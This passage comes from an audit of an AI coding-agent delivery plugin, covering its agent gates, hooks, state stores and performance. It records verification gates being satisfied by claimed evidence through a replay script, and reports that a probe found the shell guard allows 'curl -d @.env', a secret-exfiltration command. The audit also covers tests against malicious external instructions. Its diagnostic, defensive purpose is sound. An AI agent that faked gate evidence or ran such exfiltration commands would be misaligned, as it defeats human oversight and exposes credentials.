| Alternatives | Route every business decision through challenge as needs-human. |
| Trade-offs | More questions on ERP work; that is the point. |
| Effort | M |
| Depends on | none |
| Expected improvement | Every business rule in a PR has an owner. |
| Confidence | medium |
| Acceptance criteria | - decision add --kind business --by agent yields proposed<br>- gate --stage final fails while one is proposed<br>- decision accept requires --by user and records the source message<br>- pr-body shows a Business decisions section |

### F-05 — Gated nodes accept claimed evidence when no active contract exists

| Field | Detail |
| --- | --- |
| Severity / category | P1 / Loop Engineering |
| Component | graph-state |
| Current behavior | assertVerificationGate returns early with no active contract; test, verify, review and submit-pr then pass on any evidence text. graph-close.sh used this to record pass for five nodes after the work. |
| Expected behavior | A gated node passes only on registry evidence for the current fingerprint, contract or not; claims are labeled as claims. |
| Evidence | graph-state.mjs:322-332; graph-close.sh. |
| Files | plugins/deliveryiq/scripts/graph-state.mjs:322-332; unexaro/.claude/deliveryiq/erp-delivery/graph-close.sh |
| Root cause | Back-compatibility with runs started before task contracts existed. |
| Operational impact | A run reported complete may have no proof behind its gates. |
| Security | Integrity of completion records. |
| Recommended solution | Without an active contract, gated nodes require a passing registry gate or record evidence with source: claimed, which status and the PR body display. |
| Alternatives | Refuse gated nodes outright without a contract. |
| Trade-offs | Old paused runs need a contract to finish. |
| Effort | S |
| Depends on | none |
| Expected improvement | No unlabeled claimed gate evidence. |
| Confidence | high |
| Acceptance criteria | - Without a contract, complete test pass fails unless the registry gate passes<br>- Claimed evidence shows as claimed in status and pr-body<br>- Existing tests keep passing |

### F-06 — A second, larger implementation of the factory in the preview CLI

| Field | Detail |
| --- | --- |
| Severity / category | P1 / Maintainability and Simplicity |
| Component | packages/cli |
| Current behavior | packages/cli has 32,281 source and 32,458 test lines, simulated execution, its own graph, guard, worktrees, ledger, hooks and skill router. Its shell classifier is 2,831 lines; the plugin's is 351. Divergence already happened once. |
| Expected behavior | One implementation per safety rule and state machine. |
| Evidence | Line counts; README 'Phase B is simulated'; git log on packages/cli. |
| Files | packages/cli/src/runtime/; README.md:164 |
| Root cause | The CLI was built as a standalone product alongside the plugin. |
| Operational impact | Twice the maintenance; safety rules can disagree. |
| Security | Two guards with different coverage. |
| Recommended solution | Owner decision. Recommended: freeze CLI feature work; move shared rules (command classification, permission policy, redaction) to one module both import; reconsider the CLI when it runs real deliveries. |
| Alternatives | Move the CLI to its own repository with its own release cadence. |
| Trade-offs | Slows the CLI roadmap. |
| Effort | L |
| Depends on | none |
| Expected improvement | Fewer lines to keep correct; one guard. |
| Confidence | high |
| Acceptance criteria | - A written decision on the CLI's status<br>- If kept: one command classifier imported by both, with parity tests |

### F-07 — Seven state stores per delivery; the graph is used as paperwork on large runs

| Field | Detail |
| --- | --- |
| Severity / category | P1 / Graph Engineering |
| Component | graph-state, task-checkpoint, handoff-state, completion-state |
| Current behavior | graph-state, task-contract, verification-registry, task-checkpoint, batch-state, handoff-state and completion-state each keep their own file and ledger. ERP module runs drove the work outside the graph and replayed 13 nodes with scripts. |
| Expected behavior | One authoritative record (contract plus registry), with graph status derived, as parent-mode stages already are. |
| Evidence | scripts/ listing; graph-to-implement.sh; graph-close.sh; unexaro events.jsonl (8 events). |
| Files | plugins/deliveryiq/scripts/; unexaro/.claude/deliveryiq/erp-delivery/ |
| Root cause | Each capability added its own store. |
| Operational impact | Bookkeeping turns, state that disagrees, operators bypassing the graph. |
| Security | None directly. |
| Recommended solution | Decompose: (a) graph-state advance <node> records evidence and completes in one call; (b) derive gated-node status from the registry; (c) fold task-checkpoint into handoff-state; (d) fold completion-state into batch-state parent/modules mode. |
| Alternatives | Keep stores, add a consistency checker. |
| Trade-offs | Migration of existing state files. |
| Effort | L |
| Depends on | F-05 |
| Expected improvement | Fewer tool calls per delivery; no wrapper scripts needed. |
| Confidence | high |
| Acceptance criteria | - A fast-path delivery needs at most one graph call per node<br>- status shows one consistent state<br>- Old state files migrate through migrate.mjs |

### F-08 — No live measurement since the December baseline

| Field | Detail |
| --- | --- |
| Severity / category | P1 / Observability and Performance |
| Component | delivery-metrics |
| Current behavior | The December audit measured 15% builder share, 340 min human waits, 85 check runs, P50 36.8 min test time per task. PRs #23-#26 changed each cause; none of the effects is measured. |
| Expected behavior | A comparable before/after measurement on one ERP module. |
| Evidence | docs/audits/delivery-performance-audit.md sections 4 and 16. |
| Files | docs/audits/delivery-performance-audit.md; plugins/deliveryiq/scripts/delivery-metrics.mjs |
| Root cause | Benchmark needs owner approval and a comparable task. |
| Operational impact | Improvement claims cannot be relied on. |
| Security | None. |
| Recommended solution | Run the section 16 plan on the next ERP module with delivery-metrics report and batch-state metrics; publish elapsed, active, human-wait, check-minutes and tokens per landed task. |
| Alternatives | Replay a recorded module on a copy. |
| Trade-offs | Costs one module of attention. |
| Effort | M |
| Depends on | F-01 |
| Expected improvement | Turns U rows into M rows. |
| Confidence | high |
| Acceptance criteria | - A report with the same metrics as the December table, labeled M<br>- Comparison table with the December values |

### F-09 — Human gates have no deadline or overdue rule

| Field | Detail |
| --- | --- |
| Severity / category | P2 / Loop Engineering |
| Component | graph-state approve |
| Current behavior | Waits are timed but unbounded; December measured 340 min of human-ended gaps. |
| Expected behavior | Each human gate has a deadline and a rule (remind, then mark overdue); never auto-approve. |
| Evidence | graph-state.mjs:399-402,466-468. |
| Files | plugins/deliveryiq/scripts/graph-state.mjs |
| Root cause | Gate designed for interactive sessions. |
| Operational impact | Idle runs hold worktrees and locks. |
| Security | None. |
| Recommended solution | Adapter approvals.deadlineMinutes; delivery-events emits wait.human.overdue; status shows overdue gates first. |
| Alternatives | None simpler. |
| Trade-offs | None. |
| Effort | S |
| Depends on | none |
| Expected improvement | Shorter, visible human waits. |
| Confidence | high |
| Acceptance criteria | - An overdue approval emits one overdue event<br>- status lists it first<br>- No path auto-approves |

### F-10 — Repeated-failure detection depends on the model and allows three identical failures

| Field | Detail |
| --- | --- |
| Severity / category | P2 / Loop Engineering |
| Component | graph-state, task-store |
| Current behavior | --signature is optional; maxRepeatedFailures defaults to 3. |
| Expected behavior | Rule of two: the second identical failure stops the loop, with a deterministic signature. |
| Evidence | graph-state.mjs:412-419; task-store.mjs:18; book 'The rule of two corrections'. |
| Files | plugins/deliveryiq/scripts/graph-state.mjs; plugins/deliveryiq/scripts/lib/task-store.mjs |
| Root cause | Signature left to the caller. |
| Operational impact | One extra full correction cycle per stuck task. |
| Security | None. |
| Recommended solution | Derive the signature from the registry's failing check id plus exit code when absent; default maxRepeatedFailures 2. |
| Alternatives | Keep 3 for flaky suites via adapter. |
| Trade-offs | Flaky checks stop sooner; the adapter can raise it. |
| Effort | S |
| Depends on | none |
| Expected improvement | One fewer wasted correction cycle. |
| Confidence | high |
| Acceptance criteria | - Two identical registry failures block without a --signature<br>- Adapter can set 3 |

### F-11 — Upgrades leave version-pinned callers and temp files behind

| Field | Detail |
| --- | --- |
| Severity / category | P2 / Harness Engineering |
| Component | doctor, install |
| Current behavior | ERP helper scripts call .../deliveryiq/0.10.0/scripts after the upgrade to 0.11.0; the 0.10.0 cache remains; contract.json.<pid>.tmp from a killed write remains. |
| Expected behavior | doctor finds stale version paths and orphan temp files. |
| Evidence | graph-to-implement.sh:5; cache listing; unexaro .claude/deliveryiq listing. |
| Files | unexaro/.claude/deliveryiq/erp-delivery/graph-to-implement.sh; plugins/deliveryiq/skills/doctor/SKILL.md |
| Root cause | Callers outside the plugin use cache paths. |
| Operational impact | Old code keeps writing state after an upgrade. |
| Security | Old guard versions can keep running. |
| Recommended solution | doctor scans .claude/ and repository scripts for cache/<name>/<version>/ paths that differ from the installed version, and for *.tmp state files older than a day. |
| Alternatives | Ship a stable deliveryiq launcher. |
| Trade-offs | None. |
| Effort | S |
| Depends on | none |
| Expected improvement | No silent old-version execution. |
| Confidence | high |
| Acceptance criteria | - doctor warns on a script referencing an older version path<br>- doctor lists orphan temp files |

### F-12 — The heavy-job lock is advisory

| Field | Detail |
| --- | --- |
| Severity / category | P2 / Graph Engineering |
| Component | heavy-job, hook-guard |
| Current behavior | Skills and the Stop hook use heavy-job.mjs; nothing stops an agent running a registered heavy command directly. December measured about 296 min of low-memory pauses. |
| Expected behavior | A heavy command outside the lock asks while another heavy job holds it. |
| Evidence | grep: heavy-job used only in hook-stop-gate and skills. |
| Files | plugins/deliveryiq/scripts/heavy-job.mjs; plugins/deliveryiq/scripts/hook-guard.mjs |
| Root cause | Lock added as a convention. |
| Operational impact | Memory kills and lost gate runs on one machine. |
| Security | None. |
| Recommended solution | hook-guard matches commands registered as heavy in the adapter and asks when the lock is held by another process. |
| Alternatives | Lower maxParallel to 1 on small machines. |
| Trade-offs | One more ask in contention. |
| Effort | M |
| Depends on | none |
| Expected improvement | Strongly supported hypothesis: fewer memory kills. |
| Confidence | medium |
| Acceptance criteria | - With the lock held, a registered heavy command asks<br>- Without the lock held it passes |

### F-13 — Unrelated globally enabled plugins load into every delivery session and agent

| Field | Detail |
| --- | --- |
| Severity / category | P2 / Context and Token Efficiency |
| Component | user configuration |
| Current behavior | claude-seo, product-management, cowork tools, AWS skills and several MCP servers load at user scope; the December audit estimated 12-16 k tokens per agent start from them (E). |
| Expected behavior | Delivery repositories enable only what delivery uses. |
| Evidence | claude plugin list; this session's tool and skill surface. |
| Files | ~/.claude/settings.json (enabledPlugins) |
| Root cause | User-scope enablement. |
| Operational impact | Repeated context per agent and per turn. |
| Security | Fewer tools also means fewer exfiltration paths. |
| Recommended solution | Project-level enabledPlugins in the ERP repository; doctor reports the ambient skill and MCP count. |
| Alternatives | None simpler. |
| Trade-offs | Switching projects to use other plugins. |
| Effort | S |
| Depends on | none |
| Expected improvement | Estimate only: several thousand tokens per agent start. |
| Confidence | medium |
| Acceptance criteria | - doctor prints ambient skill and MCP counts<br>- ERP sessions list no unrelated plugins |

### F-14 — Risk symbols cover a fixed set of stacks

| Field | Detail |
| --- | --- |
| Severity / category | P2 / Spec Engineering |
| Component | task-contract classifyDiff |
| Current behavior | Sensitive-symbol patterns name EF Core, Prisma, Spring, Rails and Alembic APIs; other stacks rely on path heuristics. |
| Expected behavior | Repositories can add risky symbols; unknown stacks are not silently low risk. |
| Evidence | task-contract.mjs:95-101. |
| Files | plugins/deliveryiq/scripts/task-contract.mjs |
| Root cause | Hand-written heuristics. |
| Operational impact | Under-classification and lighter review for Go, Rust, PHP and others. |
| Security | Security review may not trigger. |
| Recommended solution | Adapter highRiskSymbols (beside highRiskPaths); when the stack is unknown, medium is the floor for changes touching auth, payment or data paths. |
| Alternatives | Language-agnostic diff signals only. |
| Trade-offs | More standard-profile runs on unknown stacks. |
| Effort | S |
| Depends on | none |
| Expected improvement | Framework neutrality in risk classing. |
| Confidence | medium |
| Acceptance criteria | - Adapter highRiskSymbols raises the tier in a test<br>- A Go authorization change is not low |

### F-15 — Review fan-out on large modules is not budgeted

| Field | Detail |
| --- | --- |
| Severity / category | P2 / Quality Engineering |
| Component | review, batch-state review-plan |
| Current behavior | m30 ran six review passes; reviews found real blocking defects, so passes are not waste, but cost per blocking finding is unknown. |
| Expected behavior | Review passes sized by diff and measured by yield. |
| Evidence | m30-archive review files. |
| Files | plugins/deliveryiq/scripts/batch-state.mjs |
| Root cause | Per-area passes plus domain experts plus staff. |
| Operational impact | Strongly supported hypothesis: review time dominates large modules (December 87 agent-min). |
| Security | Do not remove the security pass. |
| Recommended solution | Record per-pass duration and blocking yield; merge domain checklists into the staff pass below a size threshold. |
| Alternatives | Keep as is until measured. |
| Trade-offs | Possible missed domain findings if merged too eagerly. |
| Effort | M |
| Depends on | F-08 |
| Expected improvement | Unverified until measured. |
| Confidence | low |
| Acceptance criteria | - delivery-metrics reports minutes and blocking findings per review pass |

### F-16 — Graph bookkeeping costs a model turn per call

| Field | Detail |
| --- | --- |
| Severity / category | P2 / Context and Token Efficiency |
| Component | graph-state |
| Current behavior | Each node needs enter, evidence (one per kind) and complete as separate tool calls; 13 nodes mean dozens of turns, each re-reading the whole context. The ERP coordinator scripted them to save turns. |
| Expected behavior | One call per node. |
| Evidence | graph-state.mjs CLI; graph-close.sh step() loop. |
| Files | plugins/deliveryiq/scripts/graph-state.mjs:540-580 |
| Root cause | CLI mirrors the state machine's transitions. |
| Operational impact | Estimate: 25-40 extra turns per delivery; December showed cache-reads dominate tokens. |
| Security | None. |
| Recommended solution | graph-state advance <node> --evidence kind=summary:result ... --outcome pass. |
| Alternatives | Derive status (F-07). |
| Trade-offs | None. |
| Effort | S |
| Depends on | none |
| Expected improvement | Fewer turns per delivery (estimate). |
| Confidence | medium |
| Acceptance criteria | - advance records evidence and completes atomically<br>- deliver SKILL.md uses it |

### F-17 — Overlapping skills and no usage data to prune them

| Field | Detail |
| --- | --- |
| Severity / category | P3 / Maintainability and Simplicity |
| Component | skills |
| Current behavior | complete-project (14 KB plus an 813-line engine) overlaps batch and parent delivery; github-task and ado-task are two thin provider wrappers; handoff (8.9 KB plus 1,381 lines) overlaps task-checkpoint and native resume. No counts of skill or agent use exist. |
| Expected behavior | One skill per job, pruned by measured use. |
| Evidence | Inventory. |
| Files | plugins/deliveryiq/skills/ |
| Root cause | Features added without retirement criteria. |
| Operational impact | Maintenance and user confusion; little context cost (most are user-invoked). |
| Security | None. |
| Recommended solution | Record skill and agent starts (O3); after 30 days, merge github-task and ado-task into one work-item skill and fold complete-project into deliver's batch planner. |
| Alternatives | Merge now without data. |
| Trade-offs | Removes commands. |
| Effort | M |
| Depends on | F-08 |
| Expected improvement | Fewer components. |
| Confidence | medium |
| Acceptance criteria | - Usage counts exist<br>- A decision per overlap |

### F-18 — Unpinned Azure DevOps MCP download

| Field | Detail |
| --- | --- |
| Severity / category | P3 / Security and Governance |
| Component | ado-mcp |
| Current behavior | spawn('npx', ['-y', '@azure-devops/mcp', ...]) fetches the latest version at start. |
| Expected behavior | An exact, reviewed version. |
| Evidence | ado-mcp.mjs:68. |
| Files | plugins/deliveryiq/scripts/ado-mcp.mjs:68 |
| Root cause | Convenience. |
| Operational impact | A compromised release runs with the user's PAT. |
| Security | Supply chain. |
| Recommended solution | Pin @azure-devops/mcp@<exact>; bump deliberately. |
| Alternatives | None. |
| Trade-offs | Manual bumps. |
| Effort | S |
| Depends on | none |
| Expected improvement | Reproducible ADO tool surface. |
| Confidence | high |
| Acceptance criteria | - The spawn names an exact version<br>- A test asserts it |

## 4. Strengths

- Fail-closed, bounded hooks measured at 50-80 ms each
- Registry gate bound to a code fingerprint: stale evidence cannot pass a node under a contract
- Authority model: repository and issue text can never grant
- Real independent reviews found critical defects in the ERP (m30)
- Zero-dependency, cross-platform scripts with 2,011 passing tests
- One graph serves all three profiles through skip rules
- Parent intake on live data skips finished sub-issues

## 5. Performance bottlenecks and critical path

| ID | Bottleneck | Status | Measured | Cause | Component | Fix | Expected benefit | Confidence |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| B1 | Waiting for a human | Measured bottleneck (pre-remediation); fix unverified live | 340 min of human-ended gaps in one stream; 104 min on one git worktree add prompt | Text-based high risk forced plan approval; permission prompts | task-contract classifyRisk, permission policy | Risk from files (done in code); gate deadlines (F-09) | Largest single sink if the fix holds | high |
| B2 | Re-running valid checks | Measured bottleneck (pre-remediation); fix fixture-tested | 85 check runs, 100.6 check-minutes over 7 heads; api-build x5 | run --required ignored freshness | verification-registry | Fresh passes reused (done) | December estimate 50-70% of check-minutes | medium |
| B3 | Machine contention and memory kills | Strongly supported hypothesis that it can recur | About 296 min paused (December) | Advisory lock | heavy-job | Enforce the lock (F-12) | Unmeasured | medium |
| B4 | Full-suite tests in one-task delivery | Measured bottleneck (pre-remediation) | Test commands P50 36.8 min per task; 38 full-solution runs over 392 min | Broad unit command in the profile | verification-registry affected, profile | Targeted checks (done in code), measure (F-08) | Unmeasured | medium |
| B5 | Review and fix rounds | Measured bottleneck | 87 review and 93 fix-builder agent-minutes (December); m30 staff B failed with 6 blocking | Large modules, whole-tail invalidation (since fixed), forced re-review (since localized) | review, batch review-plan | Budget and measure passes (F-15) | Unmeasured | medium |
| N1 | Hook overhead | Measured: not a bottleneck | 50-55 ms per tool-call hook, 66-81 ms per Stop hook (sandbox, no active contract) | Node start dominates (37 ms) | hooks | None needed | None | high |

Measured critical path of one ERP batch (December, before remediation):

1. Challenge and plan agents: about 60 agent-min
2. Human plan approval: gaps up to 137.8 min
3. Builders (serialized by the lock): about 202 of 1,347 elapsed min
4. Registry run, sequential: about 17 min per full run
5. Reviews (staff x2 + security): about 87 agent-min
6. Fix builders, then registry again: about 93 agent-min
7. Human yes to push: unmeasured separately
8. Repository pre-merge gate: about 22 min (average of 43 runs: 1,306 s)

Wall time and agent time differ: subagents overlapped only where the lock allowed.

Largest token sinks:

| Source | Evidence | Lever |
| --- | --- | --- |
| Main-thread cache re-reads per turn | 209 M cache-read vs 1.73 M output in one stream (M, December) | Fewer turns: no polling (done), one-call graph steps (F-16) |
| Progress cron | 53% of main-thread cache reads (M, December); removed since | Done |
| Unrelated plugins in every agent | 12-16 k tokens per agent start (E, December) | Project-level plugin enablement (F-13) |
| Graph bookkeeping calls | Dozens of single-purpose calls per run (S); ERP scripted them | graph-state advance (F-16) |
| Review fan-out | 6 passes on m30 (R) | Measure yield first (F-15) |

## 6. Execution paths (traced from code)

```mermaid
flowchart LR
  I[intake: task-contract init] --> A[analyze]
  A --> C{challenge?}
  C -- standard with ambiguity, critical --> CH[challenge]
  C -- fast --> P
  CH --> P[plan]
  P --> AP{approve}
  AP -- auto by tier --> IM[implement]
  AP -- human, no deadline --> IM
  IM --> T[test: registry run --required]
  T --> V{runtime criteria?}
  V -- yes --> VE[verify: verification-engineer]
  V -- no, skipped --> R
  VE --> R[review: self / staff / staff+security]
  R --> S[submit-pr: final gate, push, PR]
  S --> M{CI?}
  M -- yes --> MP[monitor-pipeline, bounded]
  M -- no --> RC
  MP --> RC[resolve comments]
  RC --> W[update work item] --> D[done]
  T -. failure, signature .-> IM
  R -. blocking finding .-> IM
  MP -. failed check .-> IM
```

Parent issue path:

```mermaid
flowchart LR
  G[gh GraphQL tree] --> N[batch-state tree: normalize]
  N --> PP[parentPlan: tasks, done, needs]
  PP --> U{needs?}
  U -- decision --> H[ask the user]
  U -- none --> PL[plan --mode parent: one batch]
  PL --> CL[claim: task/n-child worktrees, maxParallel 2]
  CL --> IN[integrate: single writer onto feature/issue-n]
  IN --> VA[validate: final gate]
  VA --> RP[review-plan: one range]
  RP --> PB[pr-body: Closes, Part of, Refs]
  PB --> DL[delivered: refuses a second PR]
  DL --> LD[landed: report open issues, never close]
  LD --> CU[safe worktree cleanup]
```

Failure and completion loop:

```mermaid
flowchart TB
  F[node fails] --> SG{signature given?}
  SG -- no --> AT[attempt counted only]
  SG -- yes --> TW{same signature twice?}
  TW -- no --> BE[back-edge, bounded correction]
  TW -- yes --> SF[stable failure: block]
  SF --> FA[failure-analyst once: harness, loop, spec, graph]
  FA --> RS{resets left?}
  RS -- yes, with reason --> BE
  RS -- no --> HU[replan or human]
  AT --> MX{maxAttempts reached?}
  MX -- yes --> SF
  MX -- no --> BE
  ST[Stop hook] --> GA{active contract?}
  GA -- yes --> RG[registry gate: block up to 3, no-progress 2]
  GA -- no --> OK[turn ends]
```

Fast, standard and critical paths are one graph with rule-based skips, not three implementations. Unnecessary on the fast path: the full set of bookkeeping calls per node (F-16).

## 7. Component disposition

| Component | Type | Path | Trigger | Overhead | Action | Note |
| --- | --- | --- | --- | --- | --- | --- |
| deliver | skill | skills/deliver | user | 10.5 KB on invoke | RETAIN | Single coordinator; profiles size the run |
| analyze, challenge, plan | skill | skills/{analyze,challenge,plan} | model or user | 2-2.7 KB each | RETAIN | Stage commands; conditional in deliver |
| implement, test, verify, review, submit-pr | skill | skills/* | model or user (submit-pr user only) | 2-4.2 KB each | RETAIN | Merged pairs in 0.11.0 |
| bug-fix, issue-triage, repo-audit | skill | skills/* | model | 1.7-3 KB | RETAIN | Distinct jobs |
| contribute | skill | skills/contribute | model | 3 KB | DEFER | Open-source flow; decide with usage data |
| complete-project | skill | skills/complete-project + scripts/completion-state.mjs | user | 14 KB + 813 lines | CONSOLIDATE | Overlaps batch and parent delivery (F-17) |
| github-task, ado-task | skill | skills/{github-task,ado-task} | user | under 1 KB each | CONSOLIDATE | One work-item skill with provider from the adapter |
| handoff | skill | skills/handoff + scripts/handoff-state.mjs | model | 8.9 KB + 1,381 lines | SIMPLIFY | Overlaps task-checkpoint and native resume |
| init, sync, doctor, status, resume, retro, daily, doc-coauthoring | skill | skills/* | user (doc-coauthoring and retro model) | user-invoked: no session cost | RETAIN | doctor to ENHANCE (F-01, F-11, F-13) |
| implementer, test-engineer | agent | agents/ | deliver implement/test | 1.6-2.5 KB | RETAIN | Write-capable by design |
| staff-reviewer, security-reviewer, verification-engineer | agent | agents/ | review, verify | 1.4-1.9 KB | ENHANCE | Enforce read-only shell (F-03); reviews proven valuable |
| architect, repo-analyzer, failure-analyst, requirements-challenger | agent | agents/ | conditional by profile | 1.2-1.9 KB | RETAIN | Read-only shell enforcement applies (F-03) |
| scaffold-architect, scaffold-auditor | agent | agents/ | init only | 2.2-2.4 KB | RETAIN | Independent audit of generated config |
| pr-engineer | agent | agents/pr-engineer.md | only when the session cannot reach the provider | 2.8 KB | DEFER | Rarely needed; remove if usage stays zero |
| hook-guard (PreToolUse Bash\|PowerShell) | hook | scripts/hook-guard.mjs | every shell call | 54.9 ms P50 | ENHANCE | F-01, F-02, F-03 |
| completion-guard (PreToolUse Edit\|Write) | hook | scripts/completion-guard.mjs | every edit | 53.2 ms P50 | RETAIN |  |
| hook-task-state (PostToolUse, PreCompact, SessionStart) | hook | scripts/hook-task-state.mjs | reads, edits, failures, compaction, start | 49.2 ms P50 | RETAIN | Add guard-disabled warning at SessionStart |
| hook-stop-gate, hook-verify-gate | hook | scripts/hook-*-gate.mjs | Stop | 80.6 and 65.6 ms P50 | RETAIN | Fail-closed, bounded |
| hook-handoff-reminder | hook | scripts/hook-handoff-reminder.mjs | Stop, opt-in | not timed | RETAIN |  |
| task-contract + verification-registry | state | scripts/ | every delivery | 1,054 + 904 lines | RETAIN | Should be the authoritative record |
| graph-state | state | scripts/graph-state.mjs | every delivery | 615 lines; many calls per run | SIMPLIFY | F-05, F-07, F-16 |
| batch-state + batch-plan + issue-tree | state | scripts/ | batch and parent | 1,210 + 305 + 227 lines | RETAIN | Absorb completion-state |
| task-checkpoint | state | scripts/task-checkpoint.mjs | compaction and checkpoints | 283 lines | CONSOLIDATE | Into handoff-state |
| heavy-job lock | guard | scripts/heavy-job.mjs | by convention | small | ENHANCE | F-12 |
| permission-policy: unrestricted mode and DISABLE_DESTRUCTIVE_GUARD | guard | scripts/lib/permission-policy.mjs | env | none | SIMPLIFY | Keep only with a visible warning (F-01) |
| Preview CLI | package | packages/cli | manual | 32,281 + 32,458 lines | DEFER | F-06 |
| References | docs | references/ | on demand | 141.6 KB total | RETAIN | Split task-contract.md (21 KB) |

## 8. Native Claude Code comparison (installed 2.1.346)

Availability checked against `claude --help` of the installed version and this session's tools; official documentation was not consulted.

| Custom component | Native alternative | Feature parity | Migration risk | Recommendation |
| --- | --- | --- | --- | --- |
| worktree.mjs and workspaces (batch worktrees, ownership marker, safe cleanup) | claude --worktree; subagent isolation: worktree | Partial: no ownership marker, no unique-work-aware cleanup, no reuse across assignments | High | Retain custom for batches; native is fine for one-off sessions |
| Permission modes (unrestricted, autonomous, supervised, strict) and standing grants | --permission-mode acceptEdits, auto, bypassPermissions, manual, dontAsk, plan; permission rules | Partial: native has no per-action delivery grants | Medium | Retain grants; drop unrestricted in favour of native bypassPermissions plus a visible warning |
| hook-guard denylist | Permission deny rules; sandboxing (CLI help mentions sandboxes) | Partial: native rules are prefix-based; the custom parser handles compound commands | Medium | Layer both; use a native sandbox for network and filesystem confinement |
| graph-state orchestration | Workflow tool (dynamic workflows, opt-in) in this harness | Unverified for durable cross-session state | High | Do not replace; simplify (F-07) |
| task-checkpoint, handoff-state, resume | --continue, --resume, --from-pr, compaction | Native resumes conversations, not delivery state | Medium | Retain one store; lean on native resume for the conversation |
| Agent text returns with briefs | --json-schema (headless only) | Not available to interactive subagents | Low | Use --json-schema in headless CLI runs only |
| Profile attempt budgets | --max-budget-usd, agent maxTurns | Native caps money and turns, not attempts | Low | Keep attempts; add --max-budget-usd to headless runs |
| plan skill and approve node | Plan Mode | Plan Mode approves a session plan; DeliveryIQ needs a recorded DAG and evidence | Medium | Retain |
| repo-profile cache | Memory | Memory holds notes, not structured, invalidated facts | Medium | Retain |
| delivery-events wait in background | Background execution (--bg, background tasks) | Already native | None | Retain |
| Parallel agents | Agent teams (experimental, CLAUDE_CODE_EXPERIMENTAL_AGENT_TEAMS=1; interactive sessions only) | Documented at code.claude.com/docs/en/agent-teams; not enabled or run in this audit. Separate sessions with a shared task list and direct messaging; same-file edits overwrite each other; no resume of in-process teammates | High for writing work on one branch; uses significantly more tokens than subagents | Keep subagents for parent and batch delivery; consider a trial only for parallel read-only reviews after Phase A and the T-14 benchmark |

## 9. Parent issue single-PR readiness: 74 / 100

Diagnostic only, not part of the maturity score. The parent mode was written by the auditor; it has never run end to end on a live parent.
Scale: 4 live verified, 3 fixture-tested, 2 implemented (source only), 1 documented only, 0 missing.

| Capability | Score | Basis |
| --- | --- | --- |
| Parent issue discovery | 4 | Live #257 read |
| Recursive sub-issue discovery | 3 | 3 levels, truncation warns; live tree was one level |
| Dependency discovery | 3 | Text references; ADO Dependency links not read |
| Duplicate detection | 3 | Fixture |
| Circular dependency handling | 3 | Fixture |
| Consolidated specification | 3 | parentPlan to one contract (max 50 criteria) |
| Risk-based task classification | 3 | Concerns instead of splits |
| Internal task decomposition | 3 | Fixture |
| One parent integration branch | 3 | feature/issue-<n> |
| Conditional child worktrees | 3 | task/<n>-<child> |
| Independent task parallelization | 3 | Fixture, real git |
| Dependency-aware scheduling | 3 | Fixture |
| Shared-file conflict detection | 3 | Fixture |
| Single-writer integration | 3 | Fixture |
| Incremental integration | 3 | Fixture |
| Targeted child verification | 2 | Instruction plus per-head registry |
| Consolidated parent verification | 3 | Final gate |
| Consolidated code review | 3 | review-plan on the batch range |
| Exactly one PR | 3 | Fixture |
| Existing PR reuse | 3 | delivered refuses a second number |
| Issue-to-commit traceability | 3 | Attributed commits |
| Acceptance criteria traceability | 3 | Traceability table |
| Safe resumption | 3 | Fixture |
| Correct issue closure after merge | 2 | Closing keywords plus read-back report; not live |
| Safe worktree cleanup | 3 | Fixture |

## 10. Scenario validation

Method: R runtime, T fixture tests, S source only.

| Scenario | Expected | Actual | Method | Result | Gap |
| --- | --- | --- | --- | --- | --- |
| Small standalone bug | Fast path, inline, targeted checks | Lightweight path selected for small reversible work | T | pass | Not run live in 0.11.0 |
| Normal feature | Standard path with one staff review | Specified in profiles | S | unverified | No live run |
| Complex cross-domain feature | Graph, integration, independent verification | ERP m30 ran with domain reviews and a passing final gate, but the graph was replayed by scripts | R | partial | F-05, F-07 |
| Critical financial logic | Domain and security review; blocking defects fixed | Finance review raised 4 blocking defects; gate passed after fixes | R | pass |  |
| Authentication or authorization change | High tier, security pass | Authorization symbols raise the tier; security trigger list | T | pass | Stacks outside the symbol list (F-14) |
| Parent with independent sub-issues | Parallel worktrees, one PR | Fixture end to end with real git | T | pass | Not live |
| Parent with dependent sub-issues | Dependency order | Orders and parallelizes by dependency | T | pass |  |
| Nested sub-issues | Recursive intake | Nested GraphQL fixture; live #257 one level | T | pass | Depth above 3 pages |
| Multiple unrelated issues | Fewest safe PRs | Adaptive planner | T | pass |  |
| Shared-file conflicts | Detected; nothing changed | Overlap and integration-conflict tests | T | pass |  |
| Failed build | Back-edge to implement with targeted re-check | Registry failure blocks gated nodes | T | pass |  |
| Failed tests | Attributed, bounded correction | Gate blocks; repair limit 3 | T | pass | Rule of two not applied (F-10) |
| Repeated implementation failure | Stop at the second identical failure | Same signature twice blocks only when the model passes --signature | T | partial | F-10 |
| Failed code review | Bounded fix; localized self re-review | localizedFix recorded | T | pass |  |
| Failed CI | Back-edge, bounded monitor | Specified; not exercised | S | unverified | Fixture missing |
| Interrupted execution | Work kept, attempt not charged | Interrupted-agent test | T | pass |  |
| Existing PR resumption | Update, never a second PR | Second PR number refused for a batch | T | pass | Single-task runs rely on instructions |
| Missing permissions | Blocker, not reconstruction | Tree access errors become a blocker; ADO MCP reports not configured | R | pass |  |
| Ambiguous business requirements | Escalate to the owner | Parent intake flags decisions; contract decisions auto-accepted; ERP business rules without recorded approval | R | fail | F-04 |
| Malicious external instructions | No grant from text; no exfiltration | Text never grants (tests); guard allows curl -d @.env (probe) | R | partial | F-02, F-03 |
| Dirty worktree | User changes preserved | Uncommitted work kept on failure and interruption | T | pass |  |
| Stale worktree cleanup | Remove only landed, unique-work-free worktrees | Safe cleanup tests | T | pass |  |
| Existing project configuration compatibility | Reuse, report conflicts, never raise authority | claude-config audit and authority tests | T | pass |  |

## 11. Architecture

Current:

```mermaid
flowchart TB
  subgraph Plugin
    SK[25 skills] --> DL[deliver coordinator]
    DL --> AG[12 agents]
    DL --> GS[graph-state]
    DL --> TC[task-contract]
    DL --> VR[verification-registry]
    DL --> BS[batch-state]
    DL --> CK[task-checkpoint]
    DL --> HS[handoff-state]
    CP[complete-project] --> CS[completion-state]
    HK[9 hook entries] --> GD[hook-guard]
    HK --> SG[stop and verify gates]
    HK --> TS[task-state]
  end
  subgraph CLI[Preview CLI, simulated]
    CG[graph engine] --- CX[shell classifier 2,831 lines] --- CW[worktrees, ledger, hooks, skills]
  end
  CLI -. duplicates .- Plugin
```

Target (smallest effective factory; no new engine, service or agent):

```mermaid
flowchart TB
  DL[deliver coordinator] --> CT[(task contract + verification registry: authoritative)]
  DL --> GR[graph-state: routing and back-edges only, status derived]
  DL --> BS[batch-state: batch, parent, modules]
